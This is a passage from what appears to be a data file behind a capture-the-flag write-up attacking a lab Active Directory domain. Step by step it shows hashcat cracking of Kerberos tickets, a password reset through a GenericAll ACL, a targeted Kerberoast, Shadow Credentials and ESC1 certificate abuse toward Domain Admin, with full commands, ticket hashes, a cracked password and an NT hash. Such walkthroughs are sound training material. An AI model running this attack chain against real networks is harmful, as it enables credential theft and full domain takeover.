successfully for (Yorinobu)",
    },
    {
      label: "bash · crack Yorinobu",
      command: "hashcat yori_hash.txt /usr/share/wordlists/rockyou.txt",
      output: "hashcat (v7.1.2) starting in autodetect mode\n\nOpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]\n====================================================================================================================================================\n* Device #01: cpu-haswell-AMD Ryzen 7 5700U with Radeon Graphics, 5626/11252 MB (5626 MB allocatable), 16MCU\n\nHash-mode was not specified with -m. Attempting to auto-detect hash mode.\nThe following mode was auto-detected as the only one matching your input hash:\n\n13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol\n\nNOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!\nDo NOT report auto-detect issues unless you are certain of the hash type.\n\nMinimum password length supported by kernel: 0\nMaximum password length supported by kernel: 256\nMinimum salt length supported by kernel: 0\nMaximum salt length supported by kernel: 256\n\nHashes: 1 digests; 1 unique digests, 1 unique salts\nBitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates\nRules: 1\n\nOptimizers applied:\n* Zero-Byte\n* Not-Iterated\n* Single-Hash\n* Single-Salt\n\nATTENTION! Pure (unoptimized) backend kernels selected.\nPure kernels can crack longer passwords, but drastically reduce performance.\nIf you want to switch to optimized kernels, append -O to your commandline.\nSee the above message to find out about the exact limits.\n\nWatchdog: Temperature abort trigger set to 90c\n\nHost memory allocated for this attack: 516 MB (7460 MB free)\n\nDictionary cache hit:\n* Filename..: /usr/share/wordlists/rockyou.txt\n* Passwords.: 14344385\n* Bytes.....: 139921507\n* Keyspace..: 14344385\n\nApproaching final keyspace - workload adjusted.\n\nSession..........: hashcat\nStatus...........: Exhausted\nHash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)\nHash.Target......: $krb5tgs$23$*Yorinobu$HACKSMARTER.LOCAL$hacksmarter...088350\nTime.Started.....: Tue Dec 22 15:56:30 2026 (4 secs)\nTime.Estimated...: Tue Dec 22 15:56:34 2026 (0 secs)\nKernel.Feature...: Pure Kernel (password length 0-256 bytes)\nGuess.Base.......: File (/usr/share/wordlists/rockyou.txt)\nGuess.Queue......: 1/1 (100.00%)\nSpeed.#01........:  3597.4 kH/s (2.04ms) @ Accel:1024 Loops:1 Thr:1 Vec:8\nRecovered........: 0/1 (0.00%) Digests (total), 0/1 (0.00%) Digests (new)\nProgress.........: 14344385/14344385 (100.00%)\nRejected.........: 0/14344385 (0.00%)\nRestore.Point....: 14344385/14344385 (100.00%)\nRestore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1\nCandidate.Engine.: Device Generator\nCandidates.#01...: #!hottie -> $HEX[042a0337c2a156616d6f732103]\nHardware.Mon.#01.: Temp: 92c Util: 62%\n\nStarted: Tue Dec 22 15:56:27 2026\nStopped: Tue Dec 22 15:56:36 2026",
    },
  ],
  graphs: [
    {
      src: "bhGenericAll",
      alt: "BloodHound graph: ALT.SVC has GenericAll over YORINOBU",
      caption: "**Graph A** · [[alt.svc]] holds **GenericAll** over [[Yorinobu]] · full control of that object, including a password reset. Click any graph to enlarge.",
    },
  ],
  what: "[[bloodhound-ce-python]] and [[nxc ldap --bloodhound]] collect users, groups, ACLs, and sessions into a BloodHound zip. [[targetedKerberoast]] temporarily sets an SPN on a user that the attacker can write to, requests a TGS, then removes the SPN.",
  why: "The graph points to the next hop; the targeted roast tests whether a write permission on `servicePrincipalName` can be turned into a hash.",
  look: "[[Yorinobu]] hash is **not in rockyou** · BloodHound shows [[alt.svc]] [[GenericAll]] → [[Yorinobu]]",
},
{
  n: "05",
  title: "GenericAll → reset password",
  goal: "Use the ACL to set a known password on Yorinobu without cracking.",
  blocks: [
    {
      label: "bash · reset",
      command: "bloodyAD --host \"10.1.223.19\" -d \"DC01.hacksmarter.local\" -u \"alt.svc\" -p \"babygirl1\" set password \"yorinobu\" \"newP@ssword2026\"",
      output: "@@[+] Password changed successfully!",
    },
    {
      label: "bash · validate",
      command: "nxc ldap hacksmarter.local -u yorinobu -p newP@ssword2026",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\yorinobu:newP@ssword2026",
    },
  ],
  graphs: [
    {
      src: "bhGenericWrite",
      alt: "BloodHound graph: YORINOBU has GenericWrite over SOULKILLER.SVC",
      caption: "**Graph B** · once inside [[Yorinobu]], BloodHound shows **GenericWrite** over [[Soulkiller.svc]] · the next hop in the chain. Click any graph to enlarge.",
    },
  ],
  what: "[[bloodyAD]] talks LDAP directly. [[GenericAll]] grants full control of the target object, so [[set password]] overwrites the password without knowing the old one.",
  why: "Yorinobu's password was not in rockyou, but GenericAll permits a password reset directly.",
  look: "password reset succeeds · new credential validates over LDAP · Graph B reveals [[GenericWrite]] on [[Soulkiller.svc]]",
},
{
  n: "06",
  title: "GenericWrite → roast Soulkiller.svc",
  goal: "Abuse the write permission to add an SPN and crack the service account.",
  blocks: [
    {
      label: "bash · targeted roast",
      command: "targetedKerberoast -v -d hacksmarter.local -u yorinobu -p 'newP@ssword2026' --dc-ip 10.1.223.19",
      output: "[*] Starting kerberoast attacks\n[*] Fetching usernames from Active Directory with LDAP\n[+] Printing hash for (alt.svc)\n$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$f8fa7ac2cf7c64a17d1b40634475c73d$951e4a50976e640efbd54c093a5eae1aad31f39139c0715e6f1529d1992f34a2e1fcdf1261050041fef3f31300b05326ee560b0a0978d57f1a81c44c72212a601d8653e744394ef1aabed6f3aa5538257c083a4cee1c016bebf60593ef1983bfe1ab8e8b77b3397244edd0e9390fe77031ced6974376e1698a5b7b9f49d36e1e3f10729472cee742b07c0867b906279433c79c926445673366f68a8d8c4252f11e0d7debc86cb3d217ca74e968b74a1c2afe38f58c1eaffd0831faa105d6a6540ee58f47baef051804504bc418f994c037f3318794694d75aff47501852b7b2cac7fb9bcc31689e487d81b3f8db0c1d094124b5257be78a1174c7b3b5998bc3207f1be9b98f8ec46de7f276f15970477e3a3dc7d4cdd3f021d299c69f6728b3e82ce6f00e6b82ed38d9a027fea8dd27c21c56e3568fe8f28c9c48709b1ed813d55ff5f19745c07dc3ac4c43fb357ceebe5bdb78196c9dda1cb0fabdd5d60fe88410589ded0da958bbe14550f4a284f6b4aa5379215dc20b903ad9ccdc3d0948601915cecc2a13bae2ed498619baa5bc8da5ed294bd8d7361779538561e7dcbf8805e106942cc933ea61839a8397b32145465b559a73c0ad42f626c8b81b7c7916a739e870af0300b6d8b48a5b6e4524f2d6ca25d5a40855fafaa77b284a978fac1f5dd3c0d195ad7a175749313067cff3e5148e66548ea95bb0c36e4a03645c7317773a526fa1f37509d1fa5f4a813df7be42fbe72904de855f37215238a4139374aec410ea026964d3564a28eca1ca335948f3c68d55ed756269fdf0ef262d459c63d9a764ade3e5c4430f43db9bc14a5169ba246ea22ad0a12340d052cfc6fcee6fb19670b8c0ed44ec4555982b8ce7a50e05ca43b901828ac9e1a61028aa34c03d572e658d866853a8bf209558812b8c5b3e6fb54f4672e914428e49c8c3cf0446a09c4abe12a7f5a94b262c3ca32a4e1bb3dd6294b621c921ccead48bd51bfe0b4ca6dcfe096e290323647b83a43fee0650aa25be0bddac36296d8c6442de9abcb685fd09bd7964cd4d4cf114154ebe62c5c1300eb707966fd0be0dbe90b758c8338b8487ad8ff9231ab3c3c8c8b2f40ff145183abbaee1757dcaa82ae0fd8bf5b3bcb832c963624162f0708e406d1769de81bb483b8b70b34e5cb7f0fa147c0eaefbe5b60168c87036846660394c1e68f61a25ed4913e7b84e4f6589b262c977120884e21b7275d1ec5de05bdee79bdef3dcd6f25f2897b50c3052ef970ad317fb1b4b86240da0a154356718b822070b97a5d5b1584d03066f5cb3b4388d533dc129851d49e47c1ce9de9bd3b44e103e0997175c18239d764d219a9aad2e1ac59e6ee59df65b7a217efb87d36f6fe5606f500ae0b61fd498a344f4c681b4c89858a9f64e2f137c8d16b5b03fc19abc79c8793c981d4eaf00da1fb4b69a7171d92b634e43768ade870ec811ed3d7d23ca5dab810b794623695f0b2d25606f5a85a56d90706eae91721efcbf494786979ed49faec8884183c9c31eac4fb8459bb7bf34c0297d672702119efac058446cb\n!![VERBOSE] SPN added successfully for (Soulkiller.svc)\n!![+] Printing hash for (Soulkiller.svc)\n$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$86aa11e5175c152cd09c115da63be802$e9089b0b99a540810bb230f95bf4fbfc9b67e8a63621d1dc0841476d15c80496c34a252dd1146ed10e5cf6e6fbefb695a28046827f7c21f8345bd2cc7c2975f7854d6ed9efba6e0e9ec579859721d802c547d57b1ccf48744458455847e5635d814ba7b6c5467b8be9fe2309a10868e842702e45ddb742167f10ba2063701aba92e3edc3571f2c438f0ca25f00319ece0c98ecfd0a64740c2f56168e353bd347d4403cf2207951e7a1839536ae847a14dfcdac6c7683bc2aa7f71180336ffbcc062363f9e3c8d8ed9830fab8e88c103ada342529183455e17a78bb8d8456d73f50e5f4230fea5915622777bec74720d26f1a302ee0cc9b9b66158120b0a497c65c2bebaa12118561279b66c8cc8e6d1ee378b9edfa8c659c6997b6b985033adbc6998484cdb872c620a562737e68792f013257eadc4ec4d7817d5b6c02a94576c666686d163165640e558ca9d52159b6db628acd7d8f6ca3de1cf8f64ca6ab73aa9d9019bd4763ffae60b27ed5a4367bf043ce12bcaaecd1a36b70ed832f48416f8d9bd585870f178cad1c9fb29db2dd46005bd0072eef66626776f714f1e4968ee0a69b88103cfbd3d9e65362896b758a5e953494a972ba3a835ff22206f756737175530e1cf26dc8e40e1c08f12ec780531191ed1295202d35983421ce34d9bb4f77a71b923ad2139bf20b4c68bd988bae00cb3cfc3a83f766885e7da4bdc8c5c687646a7a8d5ea670e5b8482f0bc316c97b1565f3c2323a1dac19ae3c55ed615f24ae8f745a29ed14201a4f1882b8a295321fcafa161368d1d5af854442b8835a23b6a62321255be14f4ad1bca634a3b3f123b146a71557b3196a9a85f7113e0f565aeffdcfea93aaf2efd0229c59db3ecf29a53e9782b78b53cdb2b1068598f70427232da68164a049532688f7c4ea4e0953f56f07fa420117a7b72a7b346e4b514df21e4bc2012805861627f2b2e7239e6af388790569d857af43010cdd5502e32721c6f1162ce526ad8b676f934dc3b5e44384d2b388b8e35a489222682213d8d10260bb06cc703d274a893c2bc041caa8f83bee7e03576dba44aac9c3330b131fa0f51890007157f6959664c1feb59603f98aa219c9882062a40e13399b793065f93b1c7e3cfe27a689caa8d5b8ebb3a441c9e2d004ea3efafb0a078248269013f98d401d3073ff871ce152c5d765e8a21a4d3786ccf45a7f2ad432bac92631d2ace7125253ffcc8a443e2564d223410266524ef010a48ed011ffea9743b0c0f36b86083f5b96ccc4a70b7b5758683136453175b4435724bc64889eb37d78fd108acc0fe17baf553e7016ba3d76ff47f0a3926529e44b395dbbac958fc9264f33ab99488b67820e3ae520d8c592fd0631029e9f1dbad4156ff9a0a35205fea6888ffa197eb9305913207214fb74dbbb0bb8aa21060eafe0b9bbb5d6e5ebab39be09b090fb775d269fdfc007080bd7d30ac7d8be90c8bce187abf8837076888543c9b6e6c89d820e967b7786b0f94956882d520841a20b1fd7ef536790aa67a17172f7f5671de1f20981c2e42a8c14\n!![VERBOSE] SPN removed successfully for (Soulkiller.svc)",
    },
    {
      label: "bash · crack Soulkiller.svc",
      command: "hashcat boc_cred.txt /usr/share/wordlists/rockyou.txt",
      output: "hashcat (v7.1.2) starting in autodetect mode\n\nOpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]\n====================================================================================================================================================\n* Device #01: cpu-haswell-AMD Ryzen 7 5700U with Radeon Graphics, 5626/11252 MB (5626 MB allocatable), 16MCU\n\nHash-mode was not specified with -m. Attempting to auto-detect hash mode.\nThe following mode was auto-detected as the only one matching your input hash:\n\n13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol\n\nNOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!\nDo NOT report auto-detect issues unless you are certain of the hash type.\n\nMinimum password length supported by kernel: 0\nMaximum password length supported by kernel: 256\nMinimum salt length supported by kernel: 0\nMaximum salt length supported by kernel: 256\n\nHashes: 1 digests; 1 unique digests, 1 unique salts\nBitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates\nRules: 1\n\nOptimizers applied:\n* Zero-Byte\n* Not-Iterated\n* Single-Hash\n* Single-Salt\n\nATTENTION! Pure (unoptimized) backend kernels selected.\nPure kernels can crack longer passwords, but drastically reduce performance.\nIf you want to switch to optimized kernels, append -O to your commandline.\nSee the above message to find out about the exact limits.\n\nWatchdog: Temperature abort trigger set to 90c\n\nHost memory allocated for this attack: 516 MB (7908 MB free)\n\nDictionary cache hit:\n* Filename..: /usr/share/wordlists/rockyou.txt\n* Passwords.: 14344385\n* Bytes.....: 139921507\n* Keyspace..: 14344385\n\n$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$86aa11e5175c152cd09c115da63be802$e9089b0b99a540810bb230f95bf4fbfc9b67e8a63621d1dc0841476d15c80496c34a252dd1146ed10e5cf6e6fbefb695a28046827f7c21f8345bd2cc7c2975f7854d6ed9efba6e0e9ec579859721d802c547d57b1ccf48744458455847e5635d814ba7b6c5467b8be9fe2309a10868e842702e45ddb742167f10ba2063701aba92e3edc3571f2c438f0ca25f00319ece0c98ecfd0a64740c2f56168e353bd347d4403cf2207951e7a1839536ae847a14dfcdac6c7683bc2aa7f71180336ffbcc062363f9e3c8d8ed9830fab8e88c103ada342529183455e17a78bb8d8456d73f50e5f4230fea5915622777bec74720d26f1a302ee0cc9b9b66158120b0a497c65c2bebaa12118561279b66c8cc8e6d1ee378b9edfa8c659c6997b6b985033adbc6998484cdb872c620a562737e68792f013257eadc4ec4d7817d5b6c02a94576c666686d163165640e558ca9d52159b6db628acd7d8f6ca3de1cf8f64ca6ab73aa9d9019bd4763ffae60b27ed5a4367bf043ce12bcaaecd1a36b70ed832f48416f8d9bd585870f178cad1c9fb29db2dd46005bd0072eef66626776f714f1e4968ee0a69b88103cfbd3d9e65362896b758a5e953494a972ba3a835ff22206f756737175530e1cf26dc8e40e1c08f12ec780531191ed1295202d35983421ce34d9bb4f77a71b923ad2139bf20b4c68bd988bae00cb3cfc3a83f766885e7da4bdc8c5c687646a7a8d5ea670e5b8482f0bc316c97b1565f3c2323a1dac19ae3c55ed615f24ae8f745a29ed14201a4f1882b8a295321fcafa161368d1d5af854442b8835a23b6a62321255be14f4ad1bca634a3b3f123b146a71557b3196a9a85f7113e0f565aeffdcfea93aaf2efd0229c59db3ecf29a53e9782b78b53cdb2b1068598f70427232da68164a049532688f7c4ea4e0953f56f07fa420117a7b72a7b346e4b514df21e4bc2012805861627f2b2e7239e6af388790569d857af43010cdd5502e32721c6f1162ce526ad8b676f934dc3b5e44384d2b388b8e35a489222682213d8d10260bb06cc703d274a893c2bc041caa8f83bee7e03576dba44aac9c3330b131fa0f51890007157f6959664c1feb59603f98aa219c9882062a40e13399b793065f93b1c7e3cfe27a689caa8d5b8ebb3a441c9e2d004ea3efafb0a078248269013f98d401d3073ff871ce152c5d765e8a21a4d3786ccf45a7f2ad432bac92631d2ace7125253ffcc8a443e2564d223410266524ef010a48ed011ffea9743b0c0f36b86083f5b96ccc4a70b7b5758683136453175b4435724bc64889eb37d78fd108acc0fe17baf553e7016ba3d76ff47f0a3926529e44b395dbbac958fc9264f33ab99488b67820e3ae520d8c592fd0631029e9f1dbad4156ff9a0a35205fea6888ffa197eb9305913207214fb74dbbb0bb8aa21060eafe0b9bbb5d6e5ebab39be09b090fb775d269fdfc007080bd7d30ac7d8be90c8bce187abf8837076888543c9b6e6c89d820e967b7786b0f94956882d520841a20b1fd7ef536790aa67a17172f7f5671de1f20981c2e42a8c14:MYpassword123#\n\nSession..........: hashcat\n@@Status...........: Cracked\nHash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)\nHash.Target......: $krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacks...2a8c14\nTime.Started.....: Tue Dec 22 16:08:05 2026 (3 secs)\nTime.Estimated...: Tue Dec 22 16:08:08 2026 (0 secs)\nKernel.Feature...: Pure Kernel (password length 0-256 bytes)\nGuess.Base.......: File (/usr/share/wordlists/rockyou.txt)\nGuess.Queue......: 1/1 (100.00%)\nSpeed.#01........:  3831.4 kH/s (2.01ms) @ Accel:1024 Loops:1 Thr:1 Vec:8\n@@Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)\nProgress.........: 10846208/14344385 (75.61%)\nRejected.........: 0/10846208 (0.00%)\nRestore.Point....: 10829824/14344385 (75.50%)\nRestore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1\nCandidate.Engine.: Device Generator\nCandidates.#01...: Meangirls2010 -> MYSELFonly4EVER\nHardware.Mon.#01.: Temp: 90c Util: 55%\n\nStarted: Tue Dec 22 16:08:04 2026\nStopped: Tue Dec 22 16:08:09 2026",
    },
    {
      label: "bash · validate",
      command: "nxc ldap hacksmarter.local -u soulkiller.svc -p 'MYpassword123#'",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\soulkiller.svc:MYpassword123#",
    },
  ],
  what: "[[targetedKerberoast]] exploits **GenericWrite** over [[servicePrincipalName]]: it adds a temporary SPN, asks for the TGS, then removes the SPN. [[hashcat]] cracks the rc4 ticket offline.",
  why: "GenericWrite does not allow a password reset like GenericAll, but it does allow writing the SPN attribute — an impersonation-free path to an offline-crackable ticket.",
  look: "SPN added and removed for [[Soulkiller.svc]] · crack yields [[MYpassword123#]] · account validates over LDAP",
},
{
  n: "07",
  title: "Shadow Credentials → NT hash",
  goal: "Alternative GenericWrite abuse: add a key credential and authenticate without the password.",
  blocks: [
    {
      label: "bash · shadow credentials",
      command: "certipy-ad shadow auto -u 'yorinobu@hacksmarter.local' -p 'newP@ssword2026' -account 'soulkiller.svc' -dc-ip 10.1.223.19",
      output: "Certipy v5.1.0 - by Oliver Lyak (ly4k)\n\n[*] Targeting user 'Soulkiller.svc'\n[*] Generating certificate\n[*] Certificate generated\n[*] Generating Key Credential\n[*] Key Credential generated with DeviceID 'a3400fdf7943451391239b9cc815ce05'\n!![*] Adding Key Credential with device ID 'a3400fdf7943451391239b9cc815ce05' to the Key Credentials for 'Soulkiller.svc'\n[*] Successfully added Key Credential with device ID 'a3400fdf7943451391239b9cc815ce05' to the Key Credentials for 'Soulkiller.svc'\n[*] Authenticating as 'Soulkiller.svc' with the certificate\n[*] Certificate identities:\n[*]     No identities found in this certificate\n[*] Using principal: 'soulkiller.svc@hacksmarter.local'\n[*] Trying to get TGT...\n@@[*] Got TGT\n@@[*] Saving credential cache to 'soulkiller.svc.ccache'\n[*] Wrote credential cache to 'soulkiller.svc.ccache'\n[*] Trying to retrieve NT hash for 'soulkiller.svc'\n[*] Restoring the old Key Credentials for 'Soulkiller.svc'\n[*] Successfully restored the old Key Credentials for 'Soulkiller.svc'\n@@[*] NT hash for 'Soulkiller.svc': f4ab68f27303bcb4024650d8fc5f973a",
    },
    {
      label: "bash · validate the NT hash",
      command: "nxc ldap hacksmarter.local -u soulkiller.svc -H 'f4ab68f27303bcb4024650d8fc5f973a'",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\soulkiller.svc:f4ab68f27303bcb4024650d8fc5f973a",
    },
  ],
  what: "[[certipy-ad shadow auto]] writes a certificate to the account's `msDS-KeyCredentialLink`, authenticates via PKINIT, obtains the NT hash, then cleans up the key credential.",
  why: "Writing `msDS-KeyCredentialLink` is another way GenericWrite can be abused — no password and no crackable ticket required.",
  look: "key credential added and restored · caches a TGT · NT hash [[f4ab68f27303bcb4024650d8fc5f973a]] validates with [[-H]]",
},
{
  n: "08",
  title: "AD CS enumeration → ESC1",
  goal: "Enumerate certificate templates as the service account and find a vulnerable one.",
  blocks: [
    {
      label: "bash · collect as soulkiller.svc",
      command: "nxc ldap 10.1.223.19 -u 'soulkiller.svc' -p 'MYpassword123#' --bloodhound --collection All --dns-server 10.1.223.19",
      output: "LDAP        10.1.223.19     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hacksmarter.local) (signing:None) (channel binding:Never)\n@@LDAP        10.1.223.19     389    DC01             [+] hacksmarter.local\\soulkiller.svc:MYpassword123#\nLDAP        10.1.223.19     389    DC01             Resolved collection methods: dcom, container, session, objectprops, acl, psremote, localadmin, trusts, group, rdp\nLDAP        10.1.223.19     389    DC01             Done in 0M 54S\nLDAP        10.1.223.19     389    DC01             Compressing output into /home/iftx/.nxc/logs/DC01_10.1.223.19_2026-12-22_161521_bloodhound.zip",
    },
    {
      label: "bash · certipy find",
      command: "certipy-ad find -u 'soulkiller.svc' -p 'MYpassword123#' -dc-ip 10.1.223.19 -vulnerable -stdout",
      output: "Certipy v5.1.0 - by Oliver Lyak (ly4k)\n\n[*] Finding certificate templates\n[*] Found 34 certificate templates\n[*] Finding certificate authorities\n[*] Found 1 certificate authority\n[*] Found 12 enabled certificate templates\n[*] Finding issuance policies\n[*] Found 14 issuance policies\n[*] Found 0 OIDs linked to templates\n[*] Retrieving CA configuration for 'hacksmarter-DC01-CA' via RRP\n[!] Failed to connect to remote registry. Service should be starting now. Trying again...\n[*] Successfully retrieved CA configuration for 'hacksmarter-DC01-CA'\n[*] Checking web enrollment for CA 'hacksmarter-DC01-CA' @ 'DC01.hacksmarter.local'\n[!] Error checking web enrollment: timed out\n[!] Use -debug to print a stacktrace\nError checking web enrollment: timed out\n[!] Use -debug to print a stacktrace\n[*] Enumeration output:\n!!Certificate Authorities\n  0\n!!    CA Name                             : hacksmarter-DC01-CA\n    DNS Name                            : DC01.hacksmarter.local\n    Certificate Subject                 : CN=hacksmarter-DC01-CA, DC=hacksmarter, DC=local\n    Certificate Serial Number           : 1DBC9F9ECF287FB04FDE66106578611F\n    Certificate Validity Start          : 2025-09-21 15:32:14+00:00\n    Certificate Validity End            : 2030-09-21 15:42:14+00:00\n    Web Enrollment\n      HTTP\n        Enabled                         : False\n      HTTPS\n        Enabled                         : False\n    User Specified SAN                  : Disabled\n    Request Disposition                 : Issue\n    Enforce Encryption for Requests     : Enabled\n    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy\n    Permissions\n      Owner                             : HACKSMARTER.LOCAL\\Administrators\n      Access Rights\n        ManageCa                        : HACKSMARTER.LOCAL\\Administrators\n                                          HACKSMARTER.LOCAL\\Domain Admins\n                                          HACKSMARTER.LOCAL\\Enterprise Admins\n        ManageCertificates              : HACKSMARTER.LOCAL\\Administrators\n                                          HACKSMARTER.LOCAL\\Domain Admins\n                                          HACKSMARTER.LOCAL\\Enterprise Admins\n        Enroll                          : HACKSMARTER.LOCAL\\Authenticated Users\n!!Certificate Templates\n  0\n!!    Template Name                       : AI_Takeover\n!!    Display Name                        : AI_Takeover\n    Certificate Authorities             : hacksmarter-DC01-CA\n    Enabled                             : True\n!!    Client Authentication               : True\n    Enrollment Agent                    : False\n    Any Purpose                         : False\n!!    Enrollee Supplies Subject           : True\n    Certificate Name Flag               : EnrolleeSuppliesSubject\n    Enrollment Flag                     : IncludeSymmetricAlgorithms\n                                          PublishToDs\n    Private Key Flag                    : ExportableKey\n    Extended Key Usage                  : Client Authentication\n                                          Secure Email\n                                          Encrypting File System\n    Requires Manager Approval           : False\n    Requires Key Archival               : False\n    Authorized Signatures Required      : 0\n    Schema Version                      : 2\n    Validity Period                     : 1 year\n    Renewal Period                      : 6 weeks\n    Minimum RSA Key Length              : 2048\n    Template Created                    : 2025-09-21T16:16:36+00:00\n    Template Last Modified              : 2025-09-21T16:16:36+00:00\n    Permissions\n      Enrollment Permissions\n!!        Enrollment Rights               : HACKSMARTER.LOCAL\\Soulkiller.svc\n                                          HACKSMARTER.LOCAL\\Domain Admins\n                                          HACKSMARTER.LOCAL\\Enterprise Admins\n      Object Control Permissions\n        Owner                           : HACKSMARTER.LOCAL\\Administrator\n        Full Control Principals         : HACKSMARTER.LOCAL\\Domain Admins\n                                          HACKSMARTER.LOCAL\\Enterprise Admins\n        Write Owner Principals          : HACKSMARTER.LOCAL\\Domain Admins\n                                          HACKSMARTER.LOCAL\\Enterprise Admins\n        Write Dacl Principals           : HACKSMARTER.LOCAL\\Domain Admins\n                                          HACKSMARTER.LOCAL\\Enterprise Admins\n        Write Property Enroll           : HACKSMARTER.LOCAL\\Domain Admins\n                                          HACKSMARTER.LOCAL\\Enterprise Admins\n!!    [+] User Enrollable Principals      : HACKSMARTER.LOCAL\\Soulkiller.svc\n!!    [!] Vulnerabilities\n!!      ESC1                              : Enrollee supplies subject and template allows client authentication.",
    },
    {
      label: "bash · rerun with the NT hash",
      command: "certipy-ad find -u soulkiller.svc@hacksmarter.local -hashes 'f4ab68f27303bcb4024650d8fc5f973a' -dc-ip 10.1.223.19 -vulnerable",
      output: "Certipy v5.1.0 - by Oliver Lyak (ly4k)\n\n[*] Finding certificate templates\n[*] Found 34 certificate templates\n[*] Finding certificate authorities\n[*] Found 1 certificate authority\n[*] Found 12 enabled certificate templates\n[*] Finding issuance policies\n[*] Found 14 issuance policies\n[*] Found 0 OIDs linked to templates\n[*] Retrieving CA configuration for 'hacksmarter-DC01-CA' via RRP\n[*] Successfully retrieved CA configuration for 'hacksmarter-DC01-CA'\n[*] Checking web enrollment for CA 'hacksmarter-DC01-CA' @ 'DC01.hacksmarter.local'\n[!] Error checking web enrollment: timed out\n[!] Use -debug to print a stacktrace\n[!] Error checking web enrollment: timed out\n[!] Use -debug to print a stacktrace\n[*] Saving text output to '20261222164645_Certipy.txt'\n[*] Wrote text output to '20261222164645_Certipy.txt'\n[*] Saving JSON output to '20261222164645_Certipy.json'\n[*] Wrote JSON output to '20261222164645_Certipy.json'",
    },
  ],
  what: "[[certipy-ad find]] reads the AD CS configuration over LDAP and RRP and flags vulnerable templates. [[-vulnerable]] filters to exploitable findings.",
  why: "The domain has a certificate authority. If a template allows arbitrary subjects plus client authentication and Soulkiller.svc can enroll, a certificate can impersonate any user.",
  look: "[[AI_Takeover]] template · [[Enrollee Supplies Subject]] = True · [[Client Authentication]] = True · **ESC1** · enrollable by [[Soulkiller.svc]]",
},
{
  n: "09",
  title: "ESC1 → Domain Admin",
  goal: "Request a certificate as an Administrator UPN, authenticate by PKINIT, and grab root.txt.",
  blocks: [
    {
      label: "bash · request the certificate",
      command: "certipy-ad req -username soulkiller.svc  -hashes 'f4ab68f27303bcb4024650d8fc5f973a' -ca hacksmarter-DC01-CA -target hacksmarter.local -template AI_Takeover -upn THE_EMPEROR@hacksmarter.local -dns 10.1.223.19 -debug",
      output: "Certipy v5.1.0 - by Oliver Lyak (ly4k)\n\n[+] Nameserver: None\n[+] DC IP: None\n[+] DC Host: None\n[+] Target IP: None\n[+] Remote Name: 'hacksmarter.local'\n[+] Domain: ''\n[+] Username: 'SOULKILLER.SVC'\n[+] Trying to resolve 'hacksmarter.local' at '1.1.1.1'\n[!] DNS resolution failed: The DNS query name does not exist: hacksmarter.local.\nTraceback (most recent call last):\n  File \"/usr/lib/python3/dist-packages/certipy/lib/target.py\", line 442, in resolve\n    answers = self.resolver.resolve(hostname, tcp=self.use_tcp)\n  File \"/usr/lib/python3/dist-packages/dns/resolver.py\", line 1314, in resolve\n    (request, answer) = resolution.next_request()\n                        ~~~~~~~~~~~~~~~~~~~~~~~^^\n  File \"/usr/lib/python3/dist-packages/dns/resolver.py\", line 758, in next_request\n    raise NXDOMAIN(qnames=self.qnames_to_try, responses=self.nxdomain_responses)\ndns.resolver.NXDOMAIN: The DNS query name does not exist: hacksmarter.local.\n[+] Generating RSA key\n[*] Requesting certificate via RPC\n[+] Trying to connect to endpoint: ncacn_np:10.1.223.19[\\pipe\\cert]\n[+] Connected to endpoint: ncacn_np:10.1.223.19[\\pipe\\cert]\n[*] Request ID is 4\n@@[*] Successfully requested certificate\n[*] Got certificate with multiple identities\n!!    UPN: 'THE_EMPEROR@hacksmarter.local'\n    DNS Host Name: '10.1.223.19'\n[*] Certificate has no object SID\n[*] Try using -sid to set the object SID or see the wiki for more details\n[*] Saving certificate and private key to 'the_emperor_10.pfx'\n[+] Attempting to write data to 'the_emperor_10.pfx'\n@@[+] Data written to 'the_emperor_10.pfx'\n@@[*] Wrote certificate and private key to 'the_emperor_10.pfx'",
    },
    {
      label: "bash · authenticate with PKINIT",
      command: "certipy-ad auth -pfx the_emperor_10.pfx -dc-ip 10.1.223.19",
